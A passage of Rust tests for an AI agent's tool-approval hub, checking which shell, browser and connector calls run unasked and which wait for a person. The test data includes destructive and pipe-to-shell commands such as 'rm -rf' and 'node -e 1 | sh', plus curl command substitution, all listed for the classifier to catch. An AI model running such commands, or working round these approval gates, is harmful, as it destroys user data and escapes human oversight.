        hub.set_run_held_with_mode("nofolder", 60_000, Mode::Auto);
        let h = hub.clone();
        let t = tokio::spawn(async move {
            h.request("nofolder", "Bash", bash("printf x > out.txt"))
                .await
        });
        let q = asks.recv().await.unwrap();
        assert!(hub.respond(&q.id, Decision::Deny));
        assert_eq!(t.await.unwrap(), Decision::Deny);
        assert_eq!(classify("Bash", &bash("printf x > out.txt")), Class::Term);
        // Ask still asks about a shell edit inside the folder; Skip runs it.
        assert_eq!(policy(Mode::Ask, class("printf x > out.txt")), Policy::Ask);
        assert_eq!(
            policy(Mode::Skip, class("printf x > out.txt")),
            Policy::Allow
        );
        let _ = std::fs::remove_dir_all(&base);
    }
    /// The completion-gap review's smaller holds (docs/reviews/completion-gap-2026-10-29.md, next steps): a subshell,
    /// a substitution or a background job whose own parts all read or run the project's tests is one safe command —
    /// every command in it is judged as the ones around it are. A write in one is an edit inside the folder; a delete,
    /// a read outside it, a command it cannot read and a here-string still ask.
    #[test]
    fn a_subshell_of_safe_parts_runs_in_auto() {
        let (base, root) = work_folder("subshell");
        std::fs::create_dir_all(root.join("src")).unwrap();
        let place = Place {
            root: Some(&root),
            scratch: None,
        };
        let class = |c: &str| classify_at("Bash", &bash(c), place);
        for c in [
            "(npm test)",
            "(npm test | tail -5)",
            "(cargo test -q && cargo test --lib)",
            "(python -m unittest 2>&1 | tail -5)",
            "(ls && pwd) || echo done",
            "(date; npm test) 2>/dev/null",
            "(cd src && cat util.rs | wc -l)",
            "cd src && (cat lib.rs | wc -l)",
        ] {
            assert_eq!(class(c), Class::SafeTerm, "{c}");
        }
        for c in [
            "(cat > out.txt)",
            "(npm test | tee results.log)",
            "cd src && (cat > new.txt)",
            "(cat > a.txt && cat >> b.txt)",
        ] {
            assert_eq!(class(c), Class::Edit, "{c}");
        }
        for c in [
            "(cat > /etc/x)",
            "(cat > ../x)",
            "(cat out.txt) > /etc/x",
            "(curl -s example.test)",
            "x=$(cat f)",
            "cat <<< x > out.txt",
            "(cd .. && cat f)",
            "(cat > f) > /etc/x",
            "(sleep 1 && npm test) &",
            "echo done $(date +%F)",
            "cat <(date +%F) | head -1",
        ] {
            assert_eq!(class(c), Class::Term, "{c}");
        }
        for c in [
            "(rm -rf x)",
            "x=$(rm out.txt)",
            "(echo y; rm -rf z)",
            "(sh -c 'rm -rf x')",
        ] {
            assert_eq!(class(c), Class::Destructive, "{c}");
        }
        let _ = std::fs::remove_dir_all(&base);
    }
    /// The Sonnet bench's command for `py-metrics-convention`, arm B, exactly as the agent wrote it (the run folder is
    /// `<work>`): here-documents into three files, a `python - <<'EOF'` script that edits two more, then reads and tests.
    const BENCH_PY_METRICS: &str = r###"cd "<work>" && cat >> metrics/errors.py <<'EOF'


class InvalidSize(MetricsError):
    """A size string that parse_size does not understand."""
EOF
cat > metrics/sizes.py <<'EOF'
"""Sizes such as ``"10KB"`` or ``"1.5 MiB"`` as a whole number of bytes."""
import re
from fractions import Fraction

from .errors import InvalidSize

_UNITS = {"": 1, "b": 1}
for _i, _p in enumerate("kmgt", start=1):
    _UNITS[_p + "b"] = 1000 ** _i
    _UNITS[_p + "ib"] = 1024 ** _i
_PATTERN = re.compile(r"\s*([0-9]+(?:\.[0-9]+)?)\s*([a-z]*)\s*\Z", re.IGNORECASE)


def parse_size(text):
    """Return the size in ``text`` as an int number of bytes, rounded down.

    Examples:
        >>> parse_size("10KB")
        10000
        >>> parse_size("1.5 MiB")
        1572864
        >>> parse_size("512")
        512
        >>> parse_size("-1KB")
        Traceback (most recent call last):
        ...
        metrics.errors.InvalidSize: not a size: '-1KB'
    """
    if not isinstance(text, str):
        raise InvalidSize(f"not a size: {text!r}")
    m = _PATTERN.match(text)
    if not m or m.group(2).lower() not in _UNITS:
        raise InvalidSize(f"not a size: {text!r}")
    return int(Fraction(m.group(1)) * _UNITS[m.group(2).lower()])
EOF
cat > tests/test_sizes.py <<'EOF'
import unittest

from metrics import InvalidSize, MetricsError, parse_size


class ParseSizeTest(unittest.TestCase):
    def test_units(self):
        self.assertEqual(parse_size("512"), 512)
        self.assertEqual(parse_size("7B"), 7)
        self.assertEqual(parse_size("10KB"), 10_000)
        self.assertEqual(parse_size("2 gb"), 2 * 1000 ** 3)
        self.assertEqual(parse_size("1TB"), 1000 ** 4)
        self.assertEqual(parse_size("1KiB"), 1024)
        self.assertEqual(parse_size("1.5 MiB"), 1_572_864)
        self.assertEqual(parse_size("1 Tib"), 1024 ** 4)
        self.assertEqual(parse_size(" 3 kB "), 3000)

    def test_rounds_down(self):
        self.assertEqual(parse_size("1.9"), 1)
        self.assertEqual(parse_size("0.0015KB"), 1)
        self.assertEqual(parse_size("0.1KB"), 100)

    def test_returns_int(self):
        self.assertIsInstance(parse_size("1.5KB"), int)

    def test_errors(self):
        for bad in ("", "KB", "fast", "1 PB", "-1KB", "-1", "1.KB", "1 K B", "1,5KB", None, 5):
            with self.subTest(bad=bad):
                with self.assertRaises(InvalidSize) as cm:
                    parse_size(bad)
                self.assertIsInstance(cm.exception, MetricsError)
                self.assertIn(repr(bad), str(cm.exception))


if __name__ == "__main__":
    unittest.main()
EOF
python - <<'EOF'
import re
p='metrics/__init__.py'
s=open(p,encoding='utf-8',newline='').read()
s=s.replace("import InvalidRate, MetricsError","import InvalidRate, InvalidSize, MetricsError").replace("from .rates import parse_rate","from .rates import parse_rate\nfrom .sizes import parse_size").replace('["metrics.rates"]','["metrics.rates", "metrics.sizes"]').replace('["InvalidRate", "MetricsError", "parse_rate"]','["InvalidRate", "InvalidSize", "MetricsError", "parse_rate", "parse_size"]')
open(p,'w',encoding='utf-8',newline='').write(s)
p='CHANGELOG.md'
s=open(p,encoding='utf-8',newline='').read()
nl='\r\n' if '\r\n' in s else '\n'
s=s.replace("## Unreleased"+nl,"## Unreleased"+nl+nl+"- Added: `parse_size`, which turns strings like `10KB` or `1.5 MiB` into bytes (raises `InvalidSize`)."+nl,1)
open(p,'w',encoding='utf-8',newline='').write(s)
EOF
cat metrics/__init__.py; head -8 CHANGELOG.md; python -m unittest discover -s tests -t . 2>&1 | tail -5"###;
    /// The rest of that bench's denied command (and `py-settings-error`'s, a `python - <<'EOF'` edit of `settings.py`): an
    /// inline script is code the agent wrote, as a file it writes and runs is, and Auto already runs `python <file>` and a
    /// shell write of that file. So `python -c`, `python - <<'EOF'`, `node -e` and `node -` run in a run whose folder is
    /// known, from where the shell is, with any argument after the code in the folder. One whose code is not known here,
    /// with an option before it, an argument or a `cd` out of the folder, an unquoted here-document that substitutes a
    /// command, or in a run with no folder known still asks.
    #[tokio::test]
    async fn a_walk_away_auto_run_runs_its_own_inline_scripts_in_its_folder() {
        let (base, root) = work_folder("inline");
        for d in ["metrics", "tests", "src"] {
            std::fs::create_dir_all(root.join(d)).unwrap();
        }
        for f in [
            "metrics/errors.py",
            "metrics/__init__.py",
            "CHANGELOG.md",
            "settings.py",
        ] {
            std::fs::write(root.join(f), "x\n").unwrap();
        }
        let (hub, mut asks) = ApprovalHub::new(Mode::Ask);
        hub.set_run_held_with_mode("brief", 60_000, Mode::Auto);
        hub.set_run_root("brief", root.clone());
        let w = plain(&root).replace('\\', "/");
        let bench = BENCH_PY_METRICS.replace("<work>", &w);
        let bash_runs = [
            bench.clone(),
            format!(
                "cd \"{w}\" && python - <<'EOF'\np='settings.py'\ns=open(p,encoding='utf-8',newline='').read()\nopen(p,'w',encoding='utf-8',newline='').write(s)\nEOF"
            ),
            "python -c \"import sys; print(sys.version)\"".into(),
            "python3 -c 'print(1)' data/a.txt".into(),
            "py -c 1".into(),
            "node -e \"console.log(require('./package.json').name)\"".into(),
            "node -p \"1 + 1\"".into(),
            "node - <<'EOF'\nconsole.log(`${1 + 1}`)\nEOF".into(),
            "cd src && python - <<'EOF'\nprint(1)\nEOF".into(),
        ];
        let ps_runs = [
            "python -c \"print(1)\"",
            "node -e \"require('fs').rmSync('x')\"",
        ];
        let runs = bash_runs
            .iter()
            .map(|c| ("Bash", c.as_str()))
            .chain(ps_runs.iter().map(|c| ("PowerShell", *c)));
        for (tool, c) in runs {
            assert_eq!(
                hub.request("brief", tool, bash(c)).await,
                Decision::Allow,
                "{tool}: {c}"
            );
        }
        assert!(asks.try_recv().is_err(), "nothing was asked");
        assert_eq!(classify_in("Bash", &bash(&bench), Some(&root)), Class::Edit);
        assert_eq!(
            classify_in("Bash", &bash("python -c 1"), Some(&root)),
            Class::SafeTerm
        );
        for c in [
            "python - <<EOF\nprint(\"$(curl -s example.test)\")\nEOF",
            "python -c \"$CODE\"",
            "python -c",
            "python -X dev -c 1",
            "python -I -",
            "node --inspect -e 1",
            "node -r ./hook.js -e 1",
            "python -c 1 ../x.txt",
            "node -e 1 ~/x.js",
            "cd .. && python -c 1",
            "python -c 1 > ../out.txt",
            "node -e 1 | sh",
            "python - <<'EOF'\nprint(1)\nEOF\nrm -rf src",
        ] {
            let h = hub.clone();
            let t = tokio::spawn(async move { h.request("brief", "Bash", bash(c)).await });
            let q = asks.recv().await.unwrap();
            assert_eq!(q.label, format!("Bash: {c}"));
            assert!(hub.respond(&q.id, Decision::Deny));
            assert_eq!(t.await.unwrap(), Decision::Deny, "{c}");
        }
        // No folder known: an inline script asks, as a write does.
        assert_eq!(classify("Bash", &bash("python -c 1")), Class::Term);
        assert_eq!(classify("Bash", &bash("node -e 1")), Class::Term);
        let _ = std::fs::remove_dir_all(&base);
    }
    /// The Sonnet bench of Oct 29 2026 (`py-metrics-convention`, arm B): the walk-away run's denied call came back
    /// "Rejected by the user", and the agent stopped to ask what was objected to. A call whose question nobody answered
    /// (its hold ran out, or nobody could be asked) is denied with how to carry on; a no the person gave is told as
    /// declined, and an allowed call carries no note (W3's [`crate::refusal::Refusal`] table).
    #[tokio::test]
    async fn a_call_nobody_answered_is_denied_with_how_to_carry_on() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Ask);
        hub.set_run_held_with_mode("brief", 20, Mode::Auto);
        // W3: the note now names the call it refused.
        assert_eq!(
            hub.request_why("brief", "Bash", bash("make deploy")).await,
            (
                Decision::Deny,
                Some(Refusal::timed_out("Bash: make deploy").message())
            )
        );
        assert_eq!(asks.recv().await.unwrap().run_id, "brief");
        for told in ["Edit or Write", "test command", "carry on"] {
            assert!(NOBODY_TO_ASK.contains(told), "{told}");
        }
        // The person's own no, within the hold: W3 tells it as declined, not silently.
        hub.set_run_held_with_mode("held", 60_000, Mode::Auto);
        let h = hub.clone();
        let t =
            tokio::spawn(async move { h.request_why("held", "Bash", bash("make deploy")).await });
        let q = asks.recv().await.unwrap();
        assert!(hub.respond(&q.id, Decision::Deny));
        assert_eq!(
            t.await.unwrap(),
            (
                Decision::Deny,
                Some(Refusal::declined("Bash: make deploy").message())
            )
        );
        // A yes, and a call Auto runs without asking.
        let h = hub.clone();
        let t =
            tokio::spawn(async move { h.request_why("held", "Bash", bash("make deploy")).await });
        let q = asks.recv().await.unwrap();
        assert!(hub.respond(&q.id, Decision::Allow));
        assert_eq!(t.await.unwrap(), (Decision::Allow, None));
        assert_eq!(
            hub.request_why("held", "Bash", bash("ls")).await,
            (Decision::Allow, None)
        );
        // Nobody can be asked at all (no question stream, no chat, no hold): denied with the note too.
        drop(asks);
        hub.set_run_mode("chat", Mode::Auto);
        assert_eq!(
            hub.request_why("chat", "Bash", bash("make deploy")).await,
            (
                Decision::Deny,
                Some(Refusal::timed_out("Bash: make deploy").message())
            )
        );
        // `request` answers the same, without the note.
        assert_eq!(
            hub.request("chat", "Bash", bash("make deploy")).await,
            Decision::Deny
        );
    }
    /// The browser and computer tools stay out of the default tool list, and an agent that
    /// needs one asks for it (`request_tools`) and gets an approval prompt instead of needing a Settings switch. A yes turns
    /// the tool on for that run only, and is not remembered as a rule; a no leaves it off and is asked again next time;
    /// Skip, which asks nothing, turns it on; a run nobody watches may not turn computer use on; anything else is refused.
    #[tokio::test]
    async fn request_tools_asks_and_a_yes_turns_the_tool_on_for_that_run_only() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Auto);
        for r in ["r1", "r2", "r3"] {
            hub.set_run_mode(r, Mode::Auto);
        }
        assert!(!hub.run_tool_on("r1", "browser"));
        let ask = |run: &'static str, tool: &'static str| {
            let h = hub.clone();
            tokio::spawn(async move { h.request_tools(run, tool).await })
        };
        // A yes: the card names the tool; only that tool, in that run, is on.
        let t = ask("r1", "browser");
        let q = asks.recv().await.unwrap();
        assert_eq!(q.tool, REQUEST_TOOLS);
        assert_eq!(q.run_id, "r1");
        assert_eq!(q.input["tool"], "browser");
        assert_eq!(q.label, "Allow browser for this run");
        assert!(hub.respond(&q.id, Decision::Allow));
        assert_eq!(t.await.unwrap(), Decision::Allow);
        assert!(hub.run_tool_on("r1", "browser"));
        assert!(!hub.run_tool_on("r1", "computer"));
        assert!(!hub.run_tool_on("r2", "browser"));
        // Asked again for what is on: answered, not asked.
        assert_eq!(hub.request_tools("r1", "browser").await, Decision::Allow);
        assert!(asks.try_recv().is_err());
        // A no: it stays off, and the next request asks again.
        let t = ask("r1", "computer");
        let q = asks.recv().await.unwrap();
        assert_eq!(q.label, "Allow computer for this run");
        assert!(hub.respond(&q.id, Decision::Deny));
        assert_eq!(t.await.unwrap(), Decision::Deny);
        assert!(!hub.run_tool_on("r1", "computer"));
        let t = ask("r1", "computer");
        let q = asks.recv().await.unwrap();
        assert!(hub.respond(&q.id, Decision::Deny));
        assert_eq!(t.await.unwrap(), Decision::Deny);
        // "Always allow" is a yes for this run, never a rule: another run is asked. Changed contract (Always allow
        // scopes): its card says so ([`ONCE_TOOLS`]) and offers no "Always allow", so a stray one reads as a plain yes.
        let t = ask("r2", "browser");
        let q = asks.recv().await.unwrap();
        assert_eq!(hub.always_terms(&q.id).unwrap().once, Some(ONCE_TOOLS));
        assert!(hub.respond(&q.id, Decision::AllowAlways));
        assert_eq!(t.await.unwrap(), Decision::Allow);
        assert!(hub.run_tool_on("r2", "browser"));
        assert!(hub.always_rules().is_empty(), "{:?}", hub.always_rules());
        let t = ask("r3", "browser");
        let q = asks.recv().await.unwrap();
        assert_eq!(q.run_id, "r3");
        assert!(hub.respond(&q.id, Decision::Deny));
        assert_eq!(t.await.unwrap(), Decision::Deny);
        // Only the two tools can be asked for.
        for other in ["worktree", "Bash", "", "computer ", "BROWSER"] {
            assert_eq!(
                hub.request_tools("r1", other).await,
                Decision::Deny,
                "{other}"
            );
        }
        assert!(asks.try_recv().is_err());
        // Skip asks nothing; a run nobody watches may ask for the browser but never for computer use.
        hub.set_run_mode("skip", Mode::Skip);
        assert_eq!(hub.request_tools("skip", "browser").await, Decision::Allow);
        assert!(hub.run_tool_on("skip", "browser"));
        hub.set_run_unattended("night");
        assert_eq!(hub.request_tools("night", "computer").await, Decision::Deny);
        assert!(!hub.run_tool_on("night", "computer"));
        assert!(asks.try_recv().is_err());
        // The run ending forgets what it turned on.
        hub.detach("r1");
        assert!(!hub.run_tool_on("r1", "browser"));
        // The agent CLI's own check of the harness tool lets the call through: the harness asks with the tool in hand.
        assert_eq!(
            classify("mcp__seq__request_tools", &json!({"tool": "browser"})),
            Class::Read
        );
        assert_eq!(
            classify(REQUEST_TOOLS, &json!({"tool": "browser"})),
            Class::Destructive
        );
    }
    /// The browser harness tools (wave 28, lane BR1): a new domain is a network call, a form submit or a script run in
    /// the page is destructive, everything else the tools do is a read; the agent CLI's own check of
    /// `mcp__seq__browser_*` lets the call through because the harness asks with the host and the action in hand.
    #[test]
    fn the_browser_tool_is_judged_by_what_the_step_does() {
        let b = |a: &str| json!({ "action": a, "host": "a.test", "url": "https://a.test/" });
        assert_eq!(classify("browser", &b("open")), Class::Web);
        assert_eq!(classify("browser", &b("submit")), Class::Destructive);
        assert_eq!(classify("browser", &b("evaluate")), Class::Destructive);
        assert_eq!(classify("browser", &b("sign_in")), Class::Destructive);
        for t in [
            "mcp__seq__browser_open",
            "mcp__seq__browser_navigate",
            "mcp__seq__browser_click",
            "mcp__seq__browser_write",
            "mcp__seq__browser_act",
            "mcp__seq__browser_screenshot",
            "mcp__seq__browser_evaluate",
            "mcp__seq__browser_read",
        ] {
            assert_eq!(
                classify(t, &json!({"url": "https://a.test/"})),
                Class::Read,
                "{t}"
            );
        }
        assert_ne!(
            classify("mcp__other__browser_open", &json!({})),
            Class::Read
        );
        assert_eq!(
            classify("bot_create", &json!({"name": "Scout"})),
            Class::Destructive
        );
        assert_eq!(classify("mcp__seq__bot_create", &json!({})), Class::Read);
        assert_eq!(classify("browser", &b("download")), Class::Destructive);
        assert_eq!(classify("browser", &b("read")), Class::Read);
        assert_eq!(classify("mcp__seq__browser", &b("open")), Class::Read);
        for mode in [Mode::Ask, Mode::Auto] {
            assert_eq!(policy(mode, classify("browser", &b("open"))), Policy::Ask);
        }
        assert_eq!(
            policy(Mode::Skip, classify("browser", &b("open"))),
            Policy::Allow
        );
        for mode in [Mode::Ask, Mode::Auto, Mode::Skip] {
            assert_eq!(policy(mode, classify("browser", &b("submit"))), Policy::Ask);
            assert_eq!(
                policy(mode, classify("browser", &b("sign_in"))),
                Policy::Ask
            );
        }
        // "Always allow" is per domain, so one yes never opens every site.
        assert_eq!(rule_key("browser", &b("open")), "browser:a.test");
        assert_ne!(
            rule_key("browser", &json!({"action": "open", "host": "b.test"})),
            rule_key("browser", &b("open"))
        );
    }
    /// Ticket 80: a request to see the person's chats in this app worked, then a question about the
    /// harness's own read tool came back declined, because `mcp__seq__workspace` and `mcp__seq__memory` fell through to
    /// `Term` (asks in Ask and Auto; an unattended run is denied). The harness's read-only tools of the person's own data
    /// (`chats`, `workspace`, a memory search) are reads: Ask and Auto never stop for them. A memory write is not one.
    #[tokio::test]
    async fn the_harness_read_tools_never_ask_in_the_persons_own_chat() {
        let reads = [
            ("mcp__seq__chats", json!({"action": "list"})),
            (
                "mcp__seq__chats",
                json!({"action": "search", "query": "launch"}),
            ),
            ("mcp__seq__chats", json!({"action": "read", "chat_id": 4})),
            ("mcp__seq__workspace", json!({"action": "chats"})),
            (
                "mcp__seq__memory",
                json!({"action": "search", "query": "deploy"}),
            ),
            ("mcp__seq__memory_read", json!({"query": "deploy"})),
        ];
        for (tool, input) in &reads {
            assert_eq!(classify(tool, input), Class::Read, "{tool} {input}");
        }
        // Negative controls: a write to memory, and the same name from another server, are not the harness's reads.
        assert_ne!(
            classify(
                "mcp__seq__memory",
                &json!({"action": "write", "scope": "personal", "key": "k", "body": "b"})
            ),
            Class::Read
        );
        assert_ne!(classify("mcp__seq__memory_write", &json!({})), Class::Read);
        assert_ne!(
            classify("mcp__other__chats", &json!({"action": "list"})),
            Class::Read
        );
        let (hub, mut asks) = ApprovalHub::new(Mode::Ask);
        for mode in [Mode::Ask, Mode::Auto] {
            hub.set_run_mode("mine", mode);
            for (tool, input) in &reads {
                assert_eq!(
                    hub.request("mine", tool, input.clone()).await,
                    Decision::Allow,
                    "{mode:?} {tool}"
                );
            }
        }
        assert!(asks.try_recv().is_err(), "nothing was asked");
        // A peer's prompt never reads the person's chats or memory on its own: the person here is asked.
        hub.set_run_peer("peer-1", Mode::Auto);
        hub.set_run_root("peer-1", "/work/site".into());
        let h = hub.clone();
        let t = tokio::spawn(async move {
            h.request("peer-1", "mcp__seq__chats", json!({"action": "list"}))
                .await
        });
        let q = asks.recv().await.unwrap();
        assert_eq!(
            (q.run_id.as_str(), q.tool.as_str()),
            ("peer-1", "mcp__seq__chats")
        );
        hub.respond(&q.id, Decision::Deny);
        assert_eq!(t.await.unwrap(), Decision::Deny);
    }
    /// A shared chat's roster and task board are on every member's machine: a peer's run uses `team` unasked, with
    /// or without a folder. Control: the same run's read of the person's chats waits for an answer.
    #[tokio::test]
    async fn a_peers_run_uses_the_chats_own_roster_and_board_unasked() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Ask);
        let soon = std::time::Duration::from_millis(500);
        for mode in [Mode::Ask, Mode::Auto] {
            hub.set_run_peer("peer-1", mode);
            for action in ["who", "claim"] {
                let input = json!({"action": action, "id": "t1"});
                let got = tokio::time::timeout(soon, hub.request("peer-1", TEAM, input)).await;
                assert_eq!(got, Ok(Decision::Allow), "{mode:?} {action}");
            }
        }
        assert!(asks.try_recv().is_err(), "nothing was asked");
        let chats = hub.request("peer-1", "mcp__seq__chats", json!({"action": "list"}));
        assert!(tokio::time::timeout(soon, chats).await.is_err());
        assert_eq!(
            asks.try_recv().map(|q| q.tool).ok().as_deref(),
            Some("mcp__seq__chats")
        );
    }
    #[test]
    fn mode_matrix() {
        use Class::*;
        let row = |m| {
            [Read, Edit, SafeTerm, Term, Web, Destructive].map(|c| policy(m, c) == Policy::Allow)
        };
        assert_eq!(row(Mode::Ask), [true, false, false, false, false, false]);
        assert_eq!(row(Mode::Edits), [true, true, false, false, false, false]);
        assert_eq!(row(Mode::Auto), [true, true, true, false, false, false]);
        assert_eq!(row(Mode::Skip), [true, true, true, true, true, false]);
        // The cycle is T3 Code's three; Ask is never one of them.
        let cycle = [Mode::Edits, Mode::Auto, Mode::Skip];
        for (i, m) in cycle.iter().enumerate() {
            assert_eq!(m.next(), cycle[(i + 1) % 3]);
            assert!(cycle[i].rank() < Mode::Skip.rank() || *m == Mode::Skip);
        }
        assert_eq!(Mode::Ask.next(), Mode::Edits);
        assert!(Mode::Ask.rank() < Mode::Edits.rank() && Mode::Edits.rank() < Mode::Auto.rank());
    }

    fn edit() -> Value {
        json!({ "file_path": "a.txt" })
    }
    fn conn(id: &str) -> Value {
        json!({"connector": id, "name": "GitHub", "tool": "create_issue", "arguments": {"title": "x"}, "scope": "write"})
    }

    #[test]
    fn a_connector_call_has_its_own_class_and_the_cli_check_of_it_passes() {
        assert_eq!(classify("connector", &conn("c-github")), Class::Connector);
        assert_eq!(
            classify("mcp__seqc_github__create_issue", &json!({})),
            Class::Read
        );
        // Control: another MCP server's tool is still a terminal-class call.
        assert_eq!(
            classify("mcp__other__create_issue", &json!({})),
            Class::Term
        );
        assert_eq!(
            rule_key("connector", &conn("c-github")),
            "connector:c-github:write"
        );
        assert_eq!(
            label_for("connector", &conn("c-github")),
            "create_issue in GitHub (write)"
        );
        assert_eq!(policy(Mode::Ask, Class::Connector), Policy::Ask);
        assert_eq!(policy(Mode::Auto, Class::Connector), Policy::Ask);
        assert_eq!(policy(Mode::Skip, Class::Connector), Policy::Allow);
    }

    #[tokio::test]
    async fn the_first_call_of_each_connector_asks_in_a_friends_skip_run() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
        hub.set_run_peer("r1", Mode::Skip);
        // Through the harness approve tool too: Skip does not wave a connector's first call through.
        let h = hub.clone();
        let t =
            tokio::spawn(
                async move { h.harness_request("r1", "connector", conn("c-github")).await },
            );
        let q = asks.recv().await.unwrap();
        assert_eq!(q.label, "create_issue in GitHub (write)");
        hub.respond(&q.id, Decision::Allow);
        assert_eq!(t.await.unwrap(), Decision::Allow);
        // The second call of the same connector follows Skip; another connector asks again.
        assert_eq!(
            hub.request("r1", "connector", conn("c-github")).await,
            Decision::Allow
        );
        assert!(asks.try_recv().is_err());
        let h = hub.clone();
        let t = tokio::spawn(async move { h.request("r1", "connector", conn("c-files")).await });
        let q = asks.recv().await.unwrap();
        hub.respond(&q.id, Decision::Deny);
        assert_eq!(t.await.unwrap(), Decision::Deny);
        // A no is not remembered as seen: the next call asks again.
        let h = hub.clone();
        let t = tokio::spawn(async move { h.request("r1", "connector", conn("c-files")).await });
        let q = asks.recv().await.unwrap();
        hub.respond(&q.id, Decision::Deny);
        t.await.unwrap();
        // A new run asks again for the first connector.
        hub.set_run_peer("r2", Mode::Skip);
        let h = hub.clone();
        let t = tokio::spawn(async move { h.request("r2", "connector", conn("c-github")).await });
        let q = asks.recv().await.unwrap();
        assert_eq!(q.run_id, "r2");
        hub.respond(&q.id, Decision::Allow);
        t.await.unwrap();
    }

    #[tokio::test]
    async fn always_allow_is_a_rule_per_connector() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Ask);
        hub.set_run_mode("r1", Mode::Ask);
        let h = hub.clone();
        let t = tokio::spawn(async move { h.request("r1", "connector", conn("c-github")).await });
        let q = asks.recv().await.unwrap();
        hub.respond(&q.id, Decision::AllowAlways);
        t.await.unwrap();
        assert_eq!(
            hub.always_rules(),
            vec!["connector:c-github:write".to_string()]
        );
        // Later calls and other runs pass on the rule; another connector still asks.
        hub.set_run_mode("r2", Mode::Ask);
        assert_eq!(
            hub.request("r2", "connector", conn("c-github")).await,
            Decision::Allow
        );
        let h = hub.clone();
        let t = tokio::spawn(async move { h.request("r2", "connector", conn("c-files")).await });
        let q = asks.recv().await.unwrap();
        hub.respond(&q.id, Decision::Allow);
        t.await.unwrap();
        // In Ask, a seen connector without a rule still asks for each call.
        let h = hub.clone();
        let t = tokio::spawn(async move { h.request("r2", "connector", conn("c-files")).await });
        let q = asks.recv().await.unwrap();
        hub.respond(&q.id, Decision::Allow);
        t.await.unwrap();
        // A peer run's "Always allow" adds no rule.
        hub.set_run_peer("p1", Mode::Ask);
        let h = hub.clone();
        let t = tokio::spawn(async move { h.request("p1", "connector", conn("c-x")).await });
        let q = asks.recv().await.unwrap();
        hub.respond(&q.id, Decision::AllowAlways);
        assert_eq!(t.await.unwrap(), Decision::Allow);
        assert!(!hub
            .always_rules()
            .contains(&"connector:c-x:write".to_string()));
    }

    #[tokio::test]
    async fn an_unattended_run_never_changes_how_another_run_is_judged() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Auto);
        hub.set_run_unattended("auto-1");
        // The chat's own run (no mode of its own) still gets Auto: an edit runs without a question. Changed contract
        // (docs/POLISH-PLAN.md 0.5): only inside the run's folder, so the run is given one (`edit()` names a file in it).
        hub.set_run_root("chat", std::env::temp_dir());
        assert_eq!(hub.mode(), Mode::Auto);
        assert_eq!(hub.request("chat", "Edit", edit()).await, Decision::Allow);
        assert!(asks.try_recv().is_err());
        // The unattended run is judged as Ask: the same edit becomes a question.
        let h = hub.clone();
        let t = tokio::spawn(async move { h.request("auto-1", "Edit", edit()).await });
        let q = asks.recv().await.unwrap();
        assert_eq!((q.run_id.as_str(), q.tool.as_str()), ("auto-1", "Edit"));
        assert!(hub.respond(&q.id, Decision::Deny));
        assert_eq!(t.await.unwrap(), Decision::Deny);
        // Reads still run.
        assert_eq!(
            hub.request("auto-1", "Read", json!({})).await,
            Decision::Allow
        );
    }

    #[tokio::test]
    async fn an_unattended_run_ignores_always_allow_rules() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Auto);
        hub.add_always(rule_key("Bash", &bash("make deploy")));
        assert_eq!(
            hub.request("chat", "Bash", bash("make deploy")).await,
            Decision::Allow,
            "control: an attended run honours the rule"
        );
        hub.set_run_unattended("auto-1");
        let h = hub.clone();
        let t = tokio::spawn(async move { h.request("auto-1", "Bash", bash("make deploy")).await });
        let q = asks.recv().await.unwrap();
        // Even an "Always allow" answer from somewhere cannot add a rule for an unattended run.
        hub.respond(&q.id, Decision::AllowAlways);
        t.await.unwrap();
        assert_eq!(hub.always_rules(), vec!["Bash:make deploy".to_string()]);
    }

    #[test]
    fn the_chat_mode_switch_does_not_loosen_an_unattended_run() {
        let (hub, _asks) = ApprovalHub::new(Mode::Ask);
        hub.set_run_unattended("auto-1");
        hub.set_run_mode("chat-run", Mode::Ask);
        hub.set_mode(Mode::Skip);
        assert_eq!(hub.run_mode("auto-1"), Mode::Ask);
        assert!(hub.is_unattended("auto-1"));
        // An attended run follows the switch, as it always did.
        assert_eq!(hub.run_mode("chat-run"), Mode::Skip);
        assert!(!hub.is_unattended("chat-run"));
    }

    /// A peer run (someone else's prompt on this person's plan) waits for this person on every question its mode asks:
    /// the chat's mode switch, an "Always allow" rule from this person's own chats and an "Always allow" answer
    /// never answer the next one for them.
    #[tokio::test]
    async fn a_peer_run_is_never_approved_by_anything_but_this_persons_answer() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Auto);
        hub.add_always(rule_key("Bash", &bash("make deploy")));
        hub.set_run_peer("peer-1", Mode::Ask);
        hub.set_run_mode("chat-run", Mode::Ask);
        // The chat's mode switch moves the person's own run, never the peer run.
        hub.set_mode(Mode::Skip);
        assert_eq!(hub.run_mode("chat-run"), Mode::Skip);
        assert_eq!(hub.run_mode("peer-1"), Mode::Ask);
        assert!(hub.is_peer("peer-1") && !hub.is_unattended("peer-1"));
        // Control: the rule answers the person's own run at once.
        assert_eq!(
            hub.request("chat-run", "Bash", bash("make deploy")).await,
            Decision::Allow
        );
        // The same call in the peer run is a question, answered here only.
        let h = hub.clone();
        let t = tokio::spawn(async move { h.request("peer-1", "Bash", bash("make deploy")).await });
        let q = asks.recv().await.unwrap();
        assert_eq!(q.run_id, "peer-1");
        assert!(hub.respond(&q.id, Decision::AllowAlways));
        // "Always allow" is a yes for this call: no rule, and the CLI is not told "for the session".
        assert_eq!(t.await.unwrap(), Decision::Allow);
        assert_eq!(hub.always_rules(), vec!["Bash:make deploy".to_string()]);
        let h = hub.clone();
        let t = tokio::spawn(async move { h.request("peer-1", "Edit", edit()).await });
        let q = asks.recv().await.unwrap();
        assert_eq!((q.run_id.as_str(), q.tool.as_str()), ("peer-1", "Edit"));
        hub.respond(&q.id, Decision::Deny);
        assert_eq!(t.await.unwrap(), Decision::Deny);
        // A side thread the peer run starts is judged the same way.
        hub.inherit_run("peer-1", "t7");
        assert!(hub.is_peer("t7"));
        assert_eq!(hub.run_mode("t7"), Mode::Ask);
        // Changed contract (security review, Oct 27): a peer's reads run without a question only inside the chat's folder
        // (tests/peer_reads.rs has the matrix); with no folder set a read is a question like any other call.
        hub.set_run_root("peer-1", "/work/site".into());
        assert_eq!(
            hub.request("peer-1", "Read", json!({"file_path": "src/lib.rs"}))
                .await,
            Decision::Allow
        );
    }

    fn cu(action: &str, app: &str) -> Value {
        json!({ "action": action, "target": { "exe": app } })
